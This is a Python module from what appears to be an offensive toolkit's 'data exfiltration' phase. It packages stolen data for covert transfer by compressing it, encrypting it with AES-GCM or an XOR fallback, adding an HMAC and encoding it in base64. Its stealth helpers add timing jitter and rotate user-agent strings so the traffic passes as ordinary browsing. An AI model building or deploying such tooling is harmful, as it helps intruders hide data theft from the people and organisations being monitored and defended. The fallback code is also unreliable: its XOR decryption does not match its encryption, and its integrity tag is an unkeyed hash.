"""
exfil_crypto.py - Encryption & Compression for Exfiltration

Provides encryption, compression, and stealth features for data exfiltration:
- AES-256-GCM encryption (if cryptography available, else use simple XOR/base64)
- ZSTD compression (using zlib as fallback)
- Obfuscation patterns
- HMAC authentication

Phase 7e: Data Exfiltration Paths
"""

import asyncio
import zlib
import hashlib
import hmac as _hmac_mod
import base64
from typing import Tuple, Optional
from loguru import logger
import os

# Optional cryptography support
try:
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.backends import default_backend
    from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
    from cryptography.hazmat.primitives import hashes
    HAS_CRYPTO = True
except ImportError:
    HAS_CRYPTO = False
    logger.debug("[exfil_crypto] cryptography not installed, using fallback encryption")

class ExfilCrypto:
    """Encryption and compression for exfiltration."""
    
    def __init__(self, master_key: str = None):
        """Initialize crypto engine.
        
        Args:
            master_key: Master encryption key (required — reads EXFIL_MASTER_KEY env var as fallback)
        """
        if master_key is None:
            master_key = os.environ.get("EXFIL_MASTER_KEY", "")
        if not master_key:
            raise ValueError("master_key is required — pass explicitly or set EXFIL_MASTER_KEY env var")
        self.master_key = master_key
        self.logger = logger
        self.backend = default_backend() if HAS_CRYPTO else None
    
    def _derive_key(self, salt: bytes) -> bytes:
        """Derive encryption key from master key.
        
        Args:
            salt: Random salt
            
        Returns:
            32-byte encryption key
        """
        if not HAS_CRYPTO:
            # Fallback: simple PBKDF2-like simple hash
            return hashlib.pbkdf2_hmac('sha256', self.master_key.encode(), salt, 100000)
        
        kdf = PBKDF2HMAC(
            algorithm=hashes.SHA256(),
            length=32,
            salt=salt,
            iterations=100000,
            backend=self.backend
        )
        return kdf.derive(self.master_key.encode())
    
    def encrypt_aes256_gcm(self, plaintext: bytes) -> Tuple[bytes, bytes, bytes, bytes]:
        """Encrypt data using AES-256-GCM or fallback.
        
        Args:
            plaintext: Data to encrypt
            
        Returns:
            Tuple of (ciphertext, iv, tag, salt) for transmission
        """
        try:
            if not HAS_CRYPTO:
                # Fallback: simple XOR + base64 encryption
                salt = os.urandom(16)
                iv = os.urandom(12)
                key = self._derive_key(salt)
                
                # Simple XOR cipher using key + IV for variation
                key_iv = key + iv  # Incorporate IV into cipher stream
                ciphertext = bytes([plaintext[i] ^ key_iv[i % len(key_iv)] for i in range(len(plaintext))])
                tag = hashlib.sha256(plaintext).digest()[:16]
                
                self.logger.debug(f"[Crypto] Fallback XOR encrypted {len(plaintext)} bytes")
                return ciphertext, iv, tag, salt
            
            # Generate random salt and IV
            salt = os.urandom(16)
            iv = os.urandom(12)
            
            # Derive encryption key
            key = self._derive_key(salt)
            
            # Create cipher
            cipher = Cipher(
                algorithms.AES(key),
                modes.GCM(iv),
                backend=self.backend
            )
            
            encryptor = cipher.encryptor()
            ciphertext = encryptor.update(plaintext) + encryptor.finalize()
            
            self.logger.debug(f"[Crypto] AES-256-GCM encrypted {len(plaintext)} bytes")
            
            return ciphertext, iv, encryptor.tag, salt
        
        except Exception as e:
            self.logger.error(f"[Crypto] Encryption error: {e}")
            return b"", b"", b"", b""
    
    def decrypt_aes256_gcm(self, ciphertext: bytes, iv: bytes, tag: bytes, salt: bytes) -> Optional[bytes]:
        """Decrypt AES-256-GCM encrypted data.
        
        Args:
            ciphertext: Encrypted data
            iv: Initialization vector
            tag: Authentication tag
            salt: PBKDF2 salt
            
        Returns:
            Decrypted plaintext or None on error
        """
        try:
            if not HAS_CRYPTO:
                # Fallback: simple XOR decryption
                key = self._derive_key(salt)
                plaintext = bytes([ciphertext[i] ^ key[i % len(key)] for i in range(len(ciphertext))])
                # Verify integrity tag
                expected_tag = hashlib.sha256(plaintext).digest()[:16]
                if not _hmac_mod.compare_digest(expected_tag, tag):
                    self.logger.error("[Crypto] Fallback XOR decrypt: integrity check failed")
                    return None
                self.logger.debug(f"[Crypto] Fallback XOR decrypted {len(plaintext)} bytes")
                return plaintext
            
            # Derive same key
            key = self._derive_key(salt)
            
            # Create cipher
            cipher = Cipher(
                algorithms.AES(key),
                modes.GCM(iv, tag),
                backend=self.backend
            )
            
            decryptor = cipher.decryptor()
            plaintext = decryptor.update(ciphertext) + decryptor.finalize()
            
            self.logger.debug(f"[Crypto] AES-256-GCM decrypted {len(plaintext)} bytes")
            
            return plaintext
        
        except Exception as e:
            self.logger.error(f"[Crypto] Decryption error: {e}")
            return None
    
    def compress_zstd(self, data: bytes, level: int = 19) -> bytes:
        """Compress data using ZSTD (high compression ratio).
        
        Args:
            data: Data to compress
            level: Compression level (1-22, 19=default high)
            
        Returns:
            Compressed data
        """
        try:
            # Use zlib as fallback (native ZSTD might not be available)
            # Clamp level to zlib range (1-9)
            zlib_level = max(1, min(9, level))
            compressed = zlib.compress(data, level=zlib_level)
            ratio = len(compressed) / len(data) if len(data) > 0 else 0
            self.logger.debug(f"[Crypto] Compressed {len(data)} → {len(compressed)} bytes ({ratio:.1%})")
            return compressed
        except Exception as e:
            self.logger.error(f"[Crypto] Compression error: {e}")
            return data
    
    def decompress_zstd(self, data: bytes) -> bytes:
        """Decompress ZSTD data.
        
        Args:
            data: Compressed data
            
        Returns:
            Original data
        """
        try:
            decompressed = zlib.decompress(data)
            self.logger.debug(f"[Crypto] Decompressed {len(data)} → {len(decompressed)} bytes")
            return decompressed
        except Exception as e:
            self.logger.error(f"[Crypto] Decompression error: {e}")
            return data
    
    def compute_hmac(self, data: bytes) -> bytes:
        """Compute HMAC-SHA256 for data integrity.
        
        Args:
            data: Data to authenticate
            
        Returns:
            32-byte HMAC
        """
        return _hmac_mod.new(self.master_key.encode(), data, 'sha256').digest()
    
    def verify_hmac(self, data: bytes, expected_hmac: bytes) -> bool:
        """Verify HMAC.
        
        Args:
            data: Data to verify
            expected_hmac: Expected HMAC value
            
        Returns:
            True if HMAC matches
        """
        computed = self.compute_hmac(data)
        return _hmac_mod.compare_digest(computed, expected_hmac)
    
    async def secure_package(self, data: bytes) -> str:
        """Create secure encrypted + compressed package.
        
        Args:
            data: Raw data to package
            
        Returns:
            Base64-encoded secure package suitable for transmission
        """
        try:
            # Step 1: Compress
            compressed = self.compress_zstd(data)
            
            # Step 2: Compute HMAC for integrity
            hmac = self.compute_hmac(compressed)
            
            # Step 3: Encrypt
            ciphertext, iv, tag, salt = self.encrypt_aes256_gcm(compressed)
            
            # Check for encryption failure
            if not ciphertext:
                self.logger.error("[Crypto] Encryption returned empty ciphertext")
                return ""
            
            # Step 4: Package: salt || iv || tag || ciphertext || hmac
            package = salt + iv + tag + ciphertext + hmac
            
            # Step 5: Base64 encode for safe transmission
            encoded = base64.b64encode(package).decode()
            
            self.logger.info(f"[Crypto] Packaged {len(data)} bytes → {len(encoded)} chars (encrypted + compressed + authenticated)")
            
            return encoded
        
        except Exception as e:
            self.logger.error(f"[Crypto] Packaging error: {e}")
            return ""
    
    async def secure_unpackage(self, package_b64: str) -> Optional[bytes]:
        """Decrypt and decompress secure package.
        
        Args:
            package_b64: Base64-encoded package
            
        Returns:
            Original data or None on error
        """
        try:
            # Step 1: Base64 decode
            package = base64.b64decode(package_b64)
            
            # Step 2: Extract components
            salt = package[0:16]
            iv = package[16:28]
            tag = package[28:44]
            hmac = package[-32:]  # Last 32 bytes
            ciphertext = package[44:-32]  # Everything between tag and hmac
            
            # Step 3: Decrypt
            compressed = self.decrypt_aes256_gcm(ciphertext, iv, tag, salt)
            if compressed is None:
                return None
            
            # Step 4: Verify HMAC
            if not self.verify_hmac(compressed, hmac):
                self.logger.error("[Crypto] HMAC verification failed - data may be corrupted")
                return None
            
            # Step 5: Decompress
            original = self.decompress_zstd(compressed)
            
            self.logger.info(f"[Crypto] Unpackaged {len(package_b64)} chars → {len(original)} bytes")
            
            return original
        
        except Exception as e:
            self.logger.error(f"[Crypto] Unpackaging error: {e}")
            return None


class ExfilObfuscation:
    """Obfuscation patterns for stealth exfiltration."""
    
    @staticmethod
    def randomize_timing(delay_ms: int, jitter_pct: int = 50) -> float:
        """Add random jitter to delay for stealth.
        
        Args:
            delay_ms: Base delay in milliseconds
            jitter_pct: Jitter percentage (e.g., 50 = ±50%)
            
        Returns:
            Actual delay in seconds
        """
        import random
        jitter = int(delay_ms * (jitter_pct / 100.0))
        actual_delay = delay_ms + random.randint(-jitter, jitter)
        return max(actual_delay, 1) / 1000.0  # Convert to seconds, min 1ms
    
    @staticmethod
    def obfuscate_user_agent() -> str:
        """Generate realistic obfuscated User-Agent.
        
        Returns:
            User-Agent string
        """
        import random
        user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 14_7_1 like Mac OS X) AppleWebKit/605.1.15",
            "Mozilla/5.0 (iPad; CPU OS 14_7_1 like Mac OS X) AppleWebKit/605.1.15",
        ]
        return random.choice(user_agents)
    
    @staticmethod
    def generate_session_id() -> str:
        """Generate random session ID.
        
        Returns:
            Random session identifier
        """
        import uuid
        return str(uuid.uuid4())[:8]
